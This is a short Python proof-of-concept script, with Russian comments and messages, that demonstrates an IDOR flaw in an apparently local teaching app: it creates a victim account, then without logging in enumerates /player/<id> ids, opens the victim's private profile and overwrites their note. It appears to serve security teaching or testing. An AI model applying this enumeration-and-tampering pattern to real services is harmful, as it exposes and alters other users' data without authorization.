"""
script2.py — демонстрация IDOR в /player/<id> и /player/<id>/note.

Идентификатор записи предсказуем (автоинкремент), а владелец нигде не
проверяется. Скрипт без входа в систему перебирает id, находит чужой
профиль и изменяет чужую заметку.
"""

import random
import string

import requests

BASE_URL = "http://127.0.0.1:5000"
ID_RANGE = 60


def rand_suffix(n=6):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))


def main():
    try:
        requests.get(BASE_URL, timeout=2)
    except requests.RequestException:
        print(f"[!] не могу достучаться до {BASE_URL} — сначала запусти app.py")
        return

    print("=== IDOR (/player/<id>) ===")

    vuser = f"idor_victim_{rand_suffix()}"
    v = requests.Session()
    v.post(f"{BASE_URL}/register", data={"username": vuser, "password": "VictimPass123!"})
    v.post(f"{BASE_URL}/login", data={"username": vuser, "password": "VictimPass123!"})
    v.post(f"{BASE_URL}/track", data={"nickname": "idor-target"})
    print(f"[+] 'жертва' {vuser} добавила свой приватный профиль (владелец — только она)")
    # перебор id без входа в систему
    for pid in range(1, ID_RANGE):
        rp = requests.get(f"{BASE_URL}/player/{pid}")
        if rp.status_code == 200 and "idor-target" in rp.text:
            print(f"[+] УЯЗВИМО: без логина открыт чужой профиль id={pid} (владелец {vuser})")
            rn = requests.post(f"{BASE_URL}/player/{pid}/note", data={"note": "pwned by a stranger"})
            print(f"[+] УЯЗВИМО: без логина изменена чужая заметка (HTTP {rn.status_code})")
            return
    print("[-] профиль жертвы не найден в этом диапазоне id (приложение могло быть уже пропатчено)")


if __name__ == "__main__":
    main()
